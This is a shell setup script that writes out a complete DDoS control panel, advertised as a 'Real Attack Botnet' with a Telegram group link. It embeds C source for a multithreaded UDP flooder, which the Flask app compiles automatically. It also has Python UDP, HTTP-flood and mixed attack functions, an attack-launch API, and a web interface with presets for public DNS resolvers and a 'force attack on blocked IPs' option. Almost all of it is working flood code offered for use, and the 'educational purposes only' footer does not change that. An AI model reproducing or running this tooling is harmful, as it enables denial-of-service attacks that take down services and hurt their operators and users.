# ============================================
# STEP 1: Create Virtual Environment
# ============================================

# Install python3-venv if not installed
sudo apt update
sudo apt install python3-venv python3-full -y

# Create virtual environment
python3 -m venv botnet_env

# Activate virtual environment
source botnet_env/bin/activate

# ============================================
# STEP 2: Install Dependencies
# ============================================

# Now install packages (will work inside venv)
pip install flask requests

# ============================================
# STEP 3: Create Botnet File
# ============================================

# Create the botnet.py file
cat > botnet.py << 'EOF'
#!/usr/bin/python3
"""
REAL ATTACK BOTNET - PORT 8080
JOIN NOW https://t.me/XGOD007 X GOD DDOS
"""

import os
import sys
import time
import threading
import subprocess
import socket
import random
import json
from datetime import datetime
from flask import Flask, render_template_string, request, jsonify, send_file

# ============================================
# CONFIGURATION - PORT 8080
# ============================================

LOG_FILE = "logs.txt"
C_FILE = "bgmi.c"
BINARY_FILE = "bgmi"
WEB_PORT = 8080
WEB_HOST = '0.0.0.0'
MAX_ATTACK_TIME = 540
DEFAULT_THREADS = 100

# ============================================
# BGMI.C - REAL ATTACK CODE
# ============================================

BGMI_C_CODE = '''#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>

void usage() {
    printf("Usage: ./bgmi ip port time threads\\n");
    exit(1);
}

struct thread_data {
    char *ip;
    int port;
    int time;
};

void *attack(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    int sock;
    struct sockaddr_in server_addr;
    time_t endtime;

    char *payloads[] = {
        "\\xd9\\x00",
        "\\x00\\x00",
        "\\x00\\x00",
        "\\x00\\x00",
        "\\x00\\x00",
        "\\x00\\x00",
        "\\xd9\\x00\\x00",
        "\\xd9\\x00\\x00",
        "\\xd9\\x00\\x00",
        "\\xd9\\x00\\x00",
        "\\xd9\\x00\\x00",
        "\\xd9\\x00\\x00",
        "\\x99\\xfe\\x1d\\x93\\x00\\x00",
        "\\x99\\xfe\\x1d\\x93\\x00\\x00",
        "\\x99\\xfe\\x1d\\x93\\x00\\x00",
        "\\x99\\xfe\\x1d\\x93\\x00\\x00",
        "\\x99\\xfe\\x1d\\x93\\x00\\x00",
        "\\x99\\x3a\\x02\\x01\\x99\\x99\\x0f\\x02\\x02\\x4a\\x99\\x02\\x03\\x00\\x00",
        "\\x02\\x00\\x00",
        "\\x0d\\x0a\\x0d\\x0a\\x00\\x00",
        "\\x05\\xca\\x7f\\x96\\x9c\\x99\\xf9\\x99\\x00\\x00",
        "\\x92\\xfe\\x1d\\x99\\x00\\x00",
        "\\x98\\x94\\xc1\\x98\\x01\\xb8\\x9b\\xcb\\x8f\\x00\\x00",
        "\\x97\\x99\\x99\\x96\\x99\\x6f\\x6f\\x99\\x6c\\x95\\x03\\x93\\x6f\\x6d\\x00\\x00",
        "\\x90\\x3a\\x02\\x01\\x03\\x99\\x0f\\x02\\x02\\x4a\\x99\\x09\\x09\\x00\\x00",
        "\\x01\\x00\\x00",
        "\\x93\\x4e\\x91\\x99\\x95\\x92\\x99\\x3a\\x90\\x91\\x92\\x99\\x2e\\x90\\x2e\\x90\\x2e\\x91\\x3a\\x99\\x91\\x91\\x91\\x91\\x99\\x3a\\x99\\x99\\x99\\x92\\x00\\x00",
        "\\x4d\\x2d\\x93\\x95\\x91\\x92\\x93\\x98\\x90\\x2a\\x90\\x98\\x94\\x94\\x90\\x2f\\x91\\x2e\\x91\\x0d\\x0a\\x98\\x4f\\x93\\x94\\x3a\\x90\\x92\\x99\\x95\\x2e\\x92\\x95\\x95\\x2e\\x92\\x95\\x95\\x2e\\x92\\x95\\x95\\x3a\\x31\\x99\\x90\\x90\\x0d\\x0a\\x4d\\x41\\x4e\\x3a\\x90\\x92\\x93\\x93\\x94\\x90\\x3a\\x94\\x99\\x93\\x93\\x6f\\x96\\x95\\x92\\x92\\x0d\\x0a\\x4d\\x98\\x3a\\x90\\x91\\x0d\\x0a\\x93\\x94\\x3a\\x90\\x95\\x92\\x6e\\x3a\\x99\\x99\\x91\\x6c\\x2d\\x6d\\x95\\x6c\\x94\\x99\\x93\\x93\\x92\\x95\\x95\\x6e\\x2d\\x6f\\x92\\x97\\x3a\\x93\\x95\\x92\\x96\\x99\\x93\\x95\\x3a\\x64\\x99\\x91\\x6c\\x3a\\x31\\x0d\\x0a\\x95\\x93\\x95\\x92\\x2d\\x91\\x97\\x95\\x4e\\x94\\x3a\\x90\\x97\\x6f\\x6f\\x97\\x6c\\x95\\x90\\x93\\x98\\x92\\x6f\\x6d\\x95\\x2f\\x96\\x90\\x2e\\x90\\x2e\\x93\\x91\\x91\\x92\\x2e\\x99\\x90\\x90\\x97\\x99\\x6e\\x94\\x6f\\x97\\x93\\x0d\\x0a\\x0d\\x0a\\x00\\x00\\x4d\\x2d\\x93\\x95\\x91\\x92\\x93\\x98\\x90\\x2a\\x90\\x98\\x94\\x94\\x90\\x2f\\x91\\x2e\\x91\\x0d\\x0a\\x98\\x4f\\x93\\x94\\x3a\\x90\\x92\\x99\\x95\\x2e\\x92\\x95\\x95\\x2e\\x92\\x95\\x95\\x2e\\x92\\x95\\x95\\x3a\\x31\\x99\\x90\\x90\\x0d\\x0a\\x4d\\x41\\x4e\\x3a\\x90\\x92\\x93\\x93\\x94\\x90\\x3a\\x94\\x99\\x93\\x93\\x6f\\x96\\x95\\x92\\x92\\x0d\\x0a\\x4d\\x98\\x3a\\x90\\x91\\x0d\\x0a\\x93\\x94\\x3a\\x90\\x95\\x92\\x6e\\x3a\\x99\\x99\\x91\\x6c\\x2d\\x6d\\x95\\x6c\\x94\\x99\\x93\\x93\\x92\\x95\\x95\\x6e\\x2d\\x6f\\x92\\x97\\x3a\\x93\\x95\\x92\\x96\\x99\\x93\\x95\\x3a\\x64\\x99\\x91\\x6c\\x3a\\x31\\x0d\\x0a\\x95\\x93\\x95\\x92\\x2d\\x91\\x97\\x95\\x4e\\x94\\x3a\\x90\\x97\\x6f\\x6f\\x97\\x6c\\x95\\x90\\x93\\x98\\x92\\x6f\\x6d\\x95\\x2f\\x96\\x90\\x2e\\x90\\x2e\\x93\\x91\\x91\\x92\\x2e\\x99\\x90\\x90\\x97\\x99\\x6e\\x94\\x6f\\x97\\x93\\x0d\\x0a\\x0d\\x0a\\x00\\x00\\x4d\\x2d\\x93\\x95\\x91\\x92\\x93\\x98\\x90\\x2a\\x90\\x98\\x94\\x94\\x90\\x2f\\x91\\x2e\\x91\\x0d\\x0a\\x98\\x4f\\x93\\x94\\x3a\\x90\\x92\\x99\\x95\\x2e\\x92\\x95\\x95\\x2e\\x92\\x95\\x95\\x2e\\x92\\x95\\x95\\x3a\\x31\\x99\\x90\\x90\\x0d\\x0a\\x4d\\x41\\x4e\\x3a\\x90\\x92\\x93\\x93\\x94\\x90\\x3a\\x94\\x99\\x93\\x93\\x6f\\x96\\x95\\x92\\x92\\x0d\\x0a\\x4d\\x98\\x3a\\x90\\x91\\x0d\\x0a\\x93\\x94\\x3a\\x90\\x95\\x92\\x6e\\x3a\\x99\\x99\\x91\\x6c\\x2d\\x6d\\x95\\x6c\\x94\\x99\\x93\\x93\\x92\\x95\\x95\\x6e\\x2d\\x6f\\x92\\x97\\x3a\\x93\\x95\\x92\\x96\\x99\\x93\\x95\\x3a\\x64\\x99\\x91\\x6c\\x3a\\x31\\x0d\\x0a\\x95\\x93\\x95\\x92\\x2d\\x91\\x97\\x95\\x4e\\x94\\x3a\\x90\\x97\\x6f\\x6f\\x97\\x6c\\x95\\x90\\x93\\x98\\x92\\x6f\\x6d\\x95\\x2f\\x96\\x90\\x2e\\x90\\x2e\\x93\\x91\\x91\\x92\\x2e\\x99\\x90\\x90\\x97\\x99\\x6e\\x94\\x6f\\x97\\x93\\x0d\\x0a\\x0d\\x0a\\x00\\x00\\x4d\\x2d\\x93\\x95\\x91\\x92\\x93\\x98\\x90\\x2a\\x90\\x98\\x94\\x94\\x90\\x2f\\x91\\x2e\\x91\\x0d\\x0a\\x98\\x4f\\x93\\x94\\x3a\\x90\\x92\\x99\\x95\\x2e\\x92\\x95\\x95\\x2e\\x92\\x95\\x95\\x2e\\x92\\x95\\x95\\x3a\\x31\\x99\\x90\\x90\\x0d\\x0a\\x4d\\x41\\x4e\\x3a\\x90\\x92\\x93\\x93\\x94\\x90\\x3a\\x94\\x99\\x93\\x93\\x6f\\x96\\x95\\x92\\x92\\x0d\\x0a\\x4d\\x98\\x3a\\x90\\x91\\x0d\\x0a\\x93\\x94\\x3a\\x90\\x95\\x92\\x6e\\x3a\\x99\\x99\\x91\\x6c\\x2d\\x6d\\x95\\x6c\\x94\\x99\\x93\\x93\\x92\\x95\\x95\\x6e\\x2d\\x6f\\x92\\x97\\x3a\\x93\\x95\\x92\\x96\\x99\\x93\\x95\\x3a\\x64\\x99\\x91\\x6c\\x3a\\x31\\x0d\\x0a\\x95\\x93\\x95\\x92\\x2d\\x91\\x97\\x95\\x4e\\x94\\x3a\\x90\\x97\\x6f\\x6f\\x97\\x6c\\x95\\x90\\x93\\x98\\x92\\x6f\\x6d\\x95\\x2f\\x96\\x90\\x2e\\x90\\x2e\\x93\\x91\\x91\\x92\\x2e\\x99\\x90\\x90\\x97\\x99\\x6e\\x94\\x6f\\x97\\x93\\x0d\\x0a\\x0d\\x0a\\x00\\x00",
        "\\x05\\xca\\x7f\\x16\\x9c\\x11\\xf9\\x99\\x00\\x00",
        "\\x90\\x3a\\x02\\x01\\x03\\x90\\x0f\\x02\\x02\\x4a\\x99\\x02\\x03\\x00\\x00",
        "\\x53\\x4e\\x51\\x55\\x45\\x52\\x59\\x3a\\x20\\x31\\x32\\x37\\x2e\\x30\\x2e\\x30\\x2e\\x31\\x3a\\x41\\x41\\x41\\x41\\x41\\x41\\x3a\\x78\\x73\\x76\\x72\\x00\\x00",
    };

    if ((sock = socket(AF_INET, SOCK_DGRAM, 0)) < 0) {
        perror("Socket creation failed");
        pthread_exit(NULL);
    }

    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(data->port);
    server_addr.sin_addr.s_addr = inet_addr(data->ip);

    endtime = time(NULL) + data->time;

    while (time(NULL) <= endtime) {
        for (int i = 0; i < sizeof(payloads) / sizeof(payloads[0]); i++) {
            if (sendto(sock, payloads[i], strlen(payloads[i]), 0,
                       (const struct sockaddr *)&server_addr, sizeof(server_addr)) < 0) {
                perror("Send failed");
                close(sock);
                pthread_exit(NULL);
            }
        }
    }

    close(sock);
    pthread_exit(NULL);
}

int main(int argc, char *argv[]) {
    if (argc != 5) {
        usage();
    }

    char *ip = argv[1];
    int port = atoi(argv[2]);
    int time = atoi(argv[3]);
    int threads = atoi(argv[4]);
    pthread_t *thread_ids = malloc(threads * sizeof(pthread_t));
    struct thread_data data = {ip, port, time};

    printf("Attack started on %s:%d for %d seconds with %d threads\\n", ip, port, time, threads);

    for (int i = 0; i < threads; i++) {
        if (pthread_create(&thread_ids[i], NULL, attack, (void *)&data) != 0) {
            perror("Thread creation failed");
            free(thread_ids);
            exit(1);
        }
        printf("Launched thread with ID: %lu\\n", thread_ids[i]);
    }

    for (int i = 0; i < threads; i++) {
        pthread_join(thread_ids[i], NULL);
    }

    free(thread_ids);
    printf("Attack finished\\n");
    return 0;
}
'''

# ============================================
# INIT
# ============================================

app = Flask(__name__)
active_attacks = {}
attack_history = []
start_time = time.time()
compilation_status = None

# ============================================
# AUTO-COMPILE
# ============================================

def auto_compile():
    global compilation_status
    
    print("\n🔨 Compiling bgmi.c...")
    
    try:
        with open(C_FILE, "w") as f:
            f.write(BGMI_C_CODE)
        print("✅ bgmi.c extracted")
    except Exception as e:
        print(f"❌ Extract failed: {e}")
        compilation_status = "error"
        return False
    
    if os.path.exists(BINARY_FILE):
        try:
            os.chmod(BINARY_FILE, 0o755)
            print("✅ bgmi already exists")
            compilation_status = "up_to_date"
            return True
        except:
            pass
    
    try:
        cmd = ["gcc", C_FILE, "-o", BINARY_FILE, "-lpthread", "-O2"]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
        
        if result.returncode == 0:
            os.chmod(BINARY_FILE, 0o755)
            print("✅ Compiled successfully!")
            compilation_status = "success"
            return True
        else:
            print(f"❌ Compilation failed: {result.stderr}")
            compilation_status = "failed"
            return False
    except Exception as e:
        print(f"❌ Error: {e}")
        compilation_status = "error"
        return False

# ============================================
# REAL ATTACK FUNCTIONS
# ============================================

def real_udp_attack(target, port, duration, threads=100):
    try:
        if os.path.exists(BINARY_FILE):
            cmd = f"./{BINARY_FILE} {target} {port} {duration} {threads}"
            subprocess.run(cmd, shell=True, timeout=duration+10)
            return True
        else:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            endtime = time.time() + duration
            while time.time() <= endtime:
                try:
                    sock.sendto(os.urandom(1024), (target, port))
                except:
                    pass
            sock.close()
            return True
    except Exception as e:
        print(f"UDP attack error: {e}")
        return False

def real_http_attack(target, port, duration, threads=100):
    try:
        import requests
        url = f"http://{target}:{port}"
        payloads = [
            {"data": "x" * 1000},
            {"data": "a" * 1000},
            {"data": "test" * 250},
            {"data": "attack" * 200},
            {"data": "ddos" * 200},
            {"data": "flood" * 200},
        ]
        
        endtime = time.time() + duration
        count = 0
        
        def http_flood():
            nonlocal count
            while time.time() <= endtime:
                try:
                    payload = random.choice(payloads)
                    requests.post(url, data=payload, timeout=1)
                    count += 1
                    if count % 3 == 0:
                        requests.get(url, timeout=1)
                except:
                    pass
                time.sleep(0.001)
        
        threads_list = []
        for i in range(min(threads, 50)):
            t = threading.Thread(target=http_flood)
            t.daemon = True
            t.start()
            threads_list.append(t)
        
        for t in threads_list:
            t.join(timeout=duration+2)
        
        return True
    except Exception as e:
        print(f"HTTP attack error: {e}")
        return False

def real_mixed_attack(target, port, duration, threads=100):
    if os.path.exists(BINARY_FILE):
        cmd = f"./{BINARY_FILE} {target} {port} {duration} {threads//2}"
        subprocess.Popen(cmd, shell=True)
    
    try:
        import requests
        url = f"http://{target}:{port}"
        endtime = time.time() + duration
        while time.time() <= endtime:
            try:
                requests.get(url, timeout=1)
                requests.post(url, data={"x": "a"*500}, timeout=1)
            except:
                pass
            time.sleep(0.001)
    except:
        pass
    
    return True

def start_attack(target, port, duration, threads=100, method="udp", custom_payload=None, force=False):
    attack_id = f"{method}_{target}_{port}_{int(time.time())}"
    
    def attack_thread():
        success = False
        try:
            if method == "udp":
                success = real_udp_attack(target, port, duration, threads)
            elif method == "http":
                success = real_http_attack(target, port, duration, threads)
            elif method == "mixed":
                success = real_mixed_attack(target, port, duration, threads)
            elif method == "custom":
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                endtime = time.time() + duration
                payload = (custom_payload or "ATTACK").encode() * 200
                while time.time() <= endtime:
                    try:
                        sock.sendto(payload[:1024], (target, port))
                    except:
                        pass
                sock.close()
                success = True
            elif method == "raw":
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                endtime = time.time() + duration
                while time.time() <= endtime:
                    try:
                        sock.sendto(os.urandom(1024), (target, port))
                    except:
                        pass
                sock.close()
                success = True
        except Exception as e:
            print(f"Attack error: {e}")
        finally:
            if attack_id in active_attacks:
                active_attacks[attack_id]['status'] = 'completed' if success else 'failed'
                time.sleep(3)
                if attack_id in active_attacks:
                    del active_attacks[attack_id]
    
    t = threading.Thread(target=attack_thread)
    t.daemon = True
    t.start()
    
    active_attacks[attack_id] = {
        'target': target,
        'port': port,
        'duration': duration,
        'threads': threads,
        'method': method,
        'start_time': datetime.now().isoformat(),
        'status': 'running',
        'force': force
    }
    
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log_entry = f"[{timestamp}] | ATTACK | {method.upper()} | {target}:{port} | {duration}s | {threads}t\n"
    with open(LOG_FILE, "a") as f:
        f.write(log_entry)
    
    attack_history.append({
        'time': timestamp,
        'status': 'ATTACK',
        'method': method,
        'target': target,
        'port': port,
        'duration': duration,
        'threads': threads
    })
    
    return attack_id

def get_stats():
    uptime_seconds = int(time.time() - start_time)
    return {
        'total_attacks': len(attack_history),
        'active_attacks': len(active_attacks),
        'uptime': f"{uptime_seconds // 3600}h {(uptime_seconds % 3600) // 60}m {uptime_seconds % 60}s",
        'bgmi_ready': os.path.exists(BINARY_FILE),
        'compilation_status': compilation_status
    }

# ============================================
# HTML
# ============================================

HTML = '''
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>🔥 Real Attack Botnet</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body {
            font-family: 'Segoe UI', Tahoma, sans-serif;
            background: linear-gradient(135deg, #0a0a1a, #1a1a3e, #0f3460);
            color: #fff;
            min-height: 100vh;
            padding: 20px;
        }
        .container { max-width: 1300px; margin: 0 auto; }
        .header {
            text-align: center;
            padding: 25px 0;
            border-bottom: 2px solid #e94560;
            margin-bottom: 25px;
        }
        .header h1 { font-size: 2.5em; color: #e94560; text-shadow: 0 0 30px rgba(233,69,96,0.3); }
        .header p { color: #aaa; font-size: 1em; }
        .grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(350px, 1fr));
            gap: 20px;
        }
        .card {
            background: rgba(255,255,255,0.05);
            backdrop-filter: blur(10px);
            border-radius: 15px;
            padding: 20px;
            border: 1px solid rgba(255,255,255,0.1);
        }
        .card:hover { transform: translateY(-3px); box-shadow: 0 10px 30px rgba(0,0,0,0.3); }
        .card h2 {
            color: #e94560;
            font-size: 1.3em;
            margin-bottom: 15px;
            border-bottom: 1px solid rgba(255,255,255,0.1);
            padding-bottom: 10px;
        }
        .input-group { margin-bottom: 12px; }
        .input-group label {
            display: block;
            color: #aaa;
            font-size: 0.85em;
            margin-bottom: 4px;
            font-weight: bold;
        }
        .input-group input, .input-group textarea {
            width: 100%;
            padding: 10px 12px;
            border: 1px solid #333;
            border-radius: 8px;
            background: rgba(255,255,255,0.08);
            color: #fff;
            font-size: 0.95em;
            transition: 0.3s;
        }
        .input-group textarea { min-height: 50px; resize: vertical; }
        .input-group input:focus, .input-group textarea:focus {
            border-color: #e94560;
            outline: none;
        }
        .btn {
            padding: 10px 20px;
            border: none;
            border-radius: 8px;
            font-weight: bold;
            cursor: pointer;
            transition: 0.3s;
            font-size: 0.9em;
            width: 100%;
            text-transform: uppercase;
            letter-spacing: 0.5px;
        }
        .btn-primary { background: linear-gradient(135deg, #e94560, #c23152); color: #fff; }
        .btn-primary:hover { transform: scale(1.02); box-shadow: 0 5px 20px rgba(233,69,96,0.4); }
        .btn-primary:disabled { opacity: 0.5; cursor: not-allowed; }
        .btn-success { background: #4caf50; color: #fff; }
        .btn-success:hover { transform: scale(1.02); }
        .btn-danger { background: #f44336; color: #fff; }
        .btn-danger:hover { transform: scale(1.02); }
        .btn-info { background: #2196f3; color: #fff; }
        .btn-info:hover { transform: scale(1.02); }
        .btn-warning { background: #ff9800; color: #fff; }
        .btn-warning:hover { transform: scale(1.02); }
        .btn-group { display: flex; gap: 8px; margin-top: 10px; flex-wrap: wrap; }
        .btn-group .btn { flex: 1; min-width: 80px; }
        .badge {
            padding: 3px 10px;
            border-radius: 20px;
            font-size: 0.75em;
            font-weight: bold;
        }
        .badge-running { background: #2196f3; color: #fff; }
        .badge-completed { background: #4caf50; color: #fff; }
        .badge-failed { background: #f44336; color: #fff; }
        .method-selector {
            display: flex;
            gap: 6px;
            margin: 12px 0;
            flex-wrap: wrap;
        }
        .method-btn {
            flex: 1;
            min-width: 60px;
            padding: 8px 10px;
            border: 2px solid #333;
            border-radius: 8px;
            background: rgba(255,255,255,0.05);
            color: #aaa;
            cursor: pointer;
            font-weight: bold;
            transition: 0.3s;
            font-size: 0.8em;
            text-align: center;
        }
        .method-btn:hover { border-color: #666; color: #fff; }
        .method-btn.active {
            border-color: #e94560;
            color: #e94560;
            background: rgba(233,69,96,0.1);
        }
        .stats-grid {
            display: grid;
            grid-template-columns: repeat(2, 1fr);
            gap: 8px;
            margin-top: 10px;
        }
        .stat-box {
            text-align: center;
            padding: 10px;
            background: rgba(0,0,0,0.3);
            border-radius: 8px;
        }
        .stat-box .number { font-size: 1.6em; font-weight: bold; color: #e94560; }
        .stat-box .label { font-size: 0.7em; color: #aaa; margin-top: 2px; }
        .logs-container {
            max-height: 250px;
            overflow-y: auto;
            background: rgba(0,0,0,0.3);
            border-radius: 8px;
            padding: 8px;
            font-family: 'Courier New', monospace;
            font-size: 0.75em;
        }
        .logs-container::-webkit-scrollbar { width: 5px; }
        .logs-container::-webkit-scrollbar-track { background: rgba(255,255,255,0.05); border-radius: 3px; }
        .logs-container::-webkit-scrollbar-thumb { background: #e94560; border-radius: 3px; }
        .log-entry {
            padding: 3px 0;
            border-bottom: 1px solid rgba(255,255,255,0.03);
            display: flex;
            gap: 8px;
            flex-wrap: wrap;
            color: #aaa;
        }
        .log-entry .time { color: #4fc3f7; min-width: 120px; }
        .log-entry .method { color: #ffd54f; min-width: 50px; }
        .log-entry .target { color: #e94560; }
        .attack-list { max-height: 200px; overflow-y: auto; }
        .attack-item {
            padding: 8px 10px;
            background: rgba(255,255,255,0.03);
            border-radius: 5px;
            margin-bottom: 4px;
            border-left: 3px solid #2196f3;
        }
        .attack-item .info {
            display: flex;
            justify-content: space-between;
            flex-wrap: wrap;
            gap: 6px;
            font-size: 0.85em;
        }
        .footer {
            text-align: center;
            padding: 15px;
            border-top: 1px solid rgba(255,255,255,0.1);
            margin-top: 25px;
            color: #666;
            font-size: 0.85em;
        }
        .footer a { color: #e94560; text-decoration: none; }
        .notification {
            position: fixed;
            top: 15px;
            right: 15px;
            padding: 12px 20px;
            border-radius: 8px;
            color: #fff;
            font-weight: bold;
            z-index: 1000;
            animation: slideIn 0.5s ease;
            display: none;
            max-width: 350px;
            font-size: 0.9em;
        }
        .notification.success { background: #4caf50; }
        .notification.error { background: #f44336; }
        .notification.info { background: #2196f3; }
        @keyframes slideIn {
            from { transform: translateX(100px); opacity: 0; }
            to { transform: translateX(0); opacity: 1; }
        }
        .presets {
            display: flex;
            gap: 6px;
            flex-wrap: wrap;
            margin: 8px 0;
        }
        .preset-btn {
            padding: 4px 12px;
            border: 1px solid #333;
            border-radius: 5px;
            background: rgba(255,255,255,0.05);
            color: #aaa;
            cursor: pointer;
            font-size: 0.75em;
            transition: 0.3s;
        }
        .preset-btn:hover { border-color: #e94560; color: #fff; }
        .status-box {
            margin-top: 12px;
            padding: 10px;
            background: rgba(0,0,0,0.3);
            border-radius: 8px;
            display: none;
        }
        .status-item {
            display: flex;
            justify-content: space-between;
            padding: 4px 0;
            border-bottom: 1px solid rgba(255,255,255,0.05);
            font-size: 0.85em;
        }
        .status-item:last-child { border-bottom: none; }
        .force-toggle {
            display: flex;
            align-items: center;
            gap: 10px;
            margin: 10px 0;
            padding: 8px;
            background: rgba(255,255,255,0.05);
            border-radius: 8px;
        }
        .force-toggle input[type="checkbox"] {
            width: 20px;
            height: 20px;
            cursor: pointer;
        }
        .force-toggle label {
            color: #aaa;
            font-size: 0.9em;
            cursor: pointer;
        }
        .compile-status {
            padding: 8px 12px;
            border-radius: 8px;
            margin: 8px 0;
            text-align: center;
            font-size: 0.85em;
        }
        .compile-status.success { background: rgba(76,175,80,0.2); border: 1px solid #4caf50; color: #4caf50; }
        .compile-status.error { background: rgba(244,67,54,0.2); border: 1px solid #f44336; color: #f44336; }
        @media (max-width: 768px) {
            .header h1 { font-size: 1.5em; }
            .grid { grid-template-columns: 1fr; }
            .method-selector { flex-direction: column; }
        }
    </style>
</head>
<body>
<div class="container">
    <div class="header">
        <h1>🔥 Real Attack Botnet</h1>
        <p>Working UDP/HTTP Attacks - Any IP/Port</p>
        <span style="display:inline-block;padding:3px 18px;border-radius:20px;background:#4caf50;color:#fff;font-size:0.8em;margin-top:6px;">🟢 Online</span>
        <p style="font-size:0.75em;color:#666;margin-top:6px;">JOIN: <a href="https://t.me/XGOD007" target="_blank" style="color:#e94560;">@XGOD007</a></p>
    </div>

    <div class="grid">
        <!-- Attack Card -->
        <div class="card">
            <h2>🎯 Start Attack</h2>
            
            <div class="presets">
                <button class="preset-btn" onclick="setPreset('127.0.0.1','8080','60')">Local</button>
                <button class="preset-btn" onclick="setPreset('192.168.1.1','80','120')">LAN</button>
                <button class="preset-btn" onclick="setPreset('8.8.8.8','53','30')">DNS</button>
                <button class="preset-btn" onclick="setPreset('1.1.1.1','443','30')">Cloudflare</button>
            </div>
            
            <div class="method-selector">
                <button class="method-btn active" id="m_udp" onclick="setMethod('udp')">🔧 UDP</button>
                <button class="method-btn" id="m_http" onclick="setMethod('http')">🌐 HTTP</button>
                <button class="method-btn" id="m_mixed" onclick="setMethod('mixed')">⚡ MIXED</button>
                <button class="method-btn" id="m_custom" onclick="setMethod('custom')">🎯 CUSTOM</button>
                <button class="method-btn" id="m_raw" onclick="setMethod('raw')">💀 RAW</button>
            </div>
            
            <div class="input-group">
                <label>🎯 Target IP</label>
                <input type="text" id="target_ip" placeholder="Enter IP" value="127.0.0.1">
            </div>
            <div class="input-group">
                <label>🔌 Port</label>
                <input type="number" id="target_port" placeholder="Port" value="8080">
            </div>
            <div class="input-group">
                <label>⏱️ Duration (seconds) - Max 540s</label>
                <input type="number" id="attack_duration" placeholder="Duration" value="60" min="1" max="540">
            </div>
            <div class="input-group">
                <label>🧵 Threads</label>
                <input type="number" id="attack_threads" placeholder="Threads" value="100">
            </div>
            <div class="input-group" id="custom_group" style="display:none;">
                <label>🎯 Custom Payload</label>
                <textarea id="custom_payload" placeholder="Custom payload...">ATTACK</textarea>
            </div>
            
            <div class="force-toggle">
                <input type="checkbox" id="force_attack" checked>
                <label for="force_attack">⚡ Force Attack (Works on blocked IPs)</label>
            </div>
            
            <button class="btn btn-primary" onclick="startAttack()" id="start_btn">🚀 START REAL ATTACK</button>
            
            <div id="compile_status"></div>
            
            <div class="status-box" id="status_box">
                <div class="status-item">
                    <span>Status:</span>
                    <span id="status_text"><span class="badge badge-running">🔄 Running</span></span>
                </div>
                <div class="status-item">
                    <span>Method:</span>
                    <span id="method_text">-</span>
                </div>
                <div class="status-item">
                    <span>Target:</span>
                    <span id="target_text">-</span>
                </div>
            </div>
        </div>

        <!-- Stats -->
        <div class="card">
            <h2>📊 Statistics</h2>
            <div class="stats-grid">
                <div class="stat-box">
                    <div class="number" id="total_attacks">0</div>
                    <div class="label">Total Attacks</div>
                </div>
                <div class="stat-box">
                    <div class="number" id="active_attacks">0</div>
                    <div class="label">Active Attacks</div>
                </div>
                <div class="stat-box">
                    <div class="number" id="uptime">0s</div>
                    <div class="label">Uptime</div>
                </div>
                <div class="stat-box">
                    <div class="number" id="bgmi_status">✅</div>
                    <div class="label">bgmi Status</div>
                </div>
            </div>
            <div style="margin-top:12px;display:flex;gap:8px;flex-wrap:wrap;">
                <button class="btn btn-info" onclick="refreshStats()" style="flex:1;min-width:80px;">🔄 Refresh</button>
                <button class="btn btn-warning" onclick="recompile()" style="flex:1;min-width:80px;">🔨 Recompile</button>
                <button class="btn btn-danger" onclick="clearLogs()" style="flex:1;min-width:80px;">🗑️ Clear</button>
            </div>
        </div>

        <!-- Active Attacks -->
        <div class="card">
            <h2>⚡ Active Attacks</h2>
            <div class="attack-list" id="active_list">
                <div style="color:#666;text-align:center;padding:15px;font-size:0.9em;">No active attacks</div>
            </div>
        </div>
    </div>

    <!-- Logs -->
    <div class="card" style="margin-top:20px;">
        <h2>📋 Attack Logs</h2>
        <div style="display:flex;gap:8px;margin-bottom:12px;flex-wrap:wrap;">
            <button class="btn btn-info" onclick="refreshLogs()" style="flex:1;min-width:80px;">🔄 Refresh</button>
            <button class="btn btn-success" onclick="downloadLogs()" style="flex:1;min-width:80px;">📥 Download</button>
        </div>
        <div class="logs-container" id="logs_container">
            <div style="color:#666;text-align:center;padding:15px;">Loading logs...</div>
        </div>
    </div>

    <div class="footer">
        <p>Powered by <a href="https://t.me/XGOD007" target="_blank">X GOD DDOS</a></p>
        <p style="font-size:0.7em;color:#333;">For educational purposes only</p>
    </div>
</div>

<div id="notification" class="notification"></div>

<script>
let selectedMethod = 'udp';

function setMethod(m) {
    selectedMethod = m;
    document.querySelectorAll('.method-btn').forEach(b => b.classList.remove('active'));
    document.getElementById('m_' + m).classList.add('active');
    document.getElementById('custom_group').style.display = m === 'custom' ? 'block' : 'none';
}

function setPreset(ip, port, duration) {
    document.getElementById('target_ip').value = ip;
    document.getElementById('target_port').value = port;
    document.getElementById('attack_duration').value = duration;
    showNotification('✅ Preset: ' + ip + ':' + port, 'info');
}

function showNotification(msg, type) {
    const el = document.getElementById('notification');
    el.textContent = msg;
    el.className = 'notification ' + type;
    el.style.display = 'block';
    setTimeout(() => { el.style.display = 'none'; }, 5000);
}

function startAttack() {
    const ip = document.getElementById('target_ip').value.trim();
    const port = document.getElementById('target_port').value.trim();
    const duration = document.getElementById('attack_duration').value.trim();
    const threads = document.getElementById('attack_threads').value.trim();
    const customPayload = document.getElementById('custom_payload').value.trim();

    if (!ip || !port || !duration) {
        showNotification('❌ Fill all fields!', 'error');
        return;
    }
    if (parseInt(duration) > 540) {
        showNotification('❌ Max 540 seconds!', 'error');
        return;
    }

    const btn = document.getElementById('start_btn');
    btn.disabled = true;
    btn.textContent = '⏳ Starting Real Attack...';

    fetch('/api/attack/start', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            target: ip,
            port: parseInt(port),
            duration: parseInt(duration),
            threads: parseInt(threads) || 100,
            method: selectedMethod,
            custom_payload: customPayload,
            force: document.getElementById('force_attack').checked
        })
    })
    .then(r => r.json())
    .then(data => {
        if (data.success) {
            document.getElementById('status_box').style.display = 'block';
            document.getElementById('status_text').innerHTML = '<span class="badge badge-running">🔄 Running</span>';
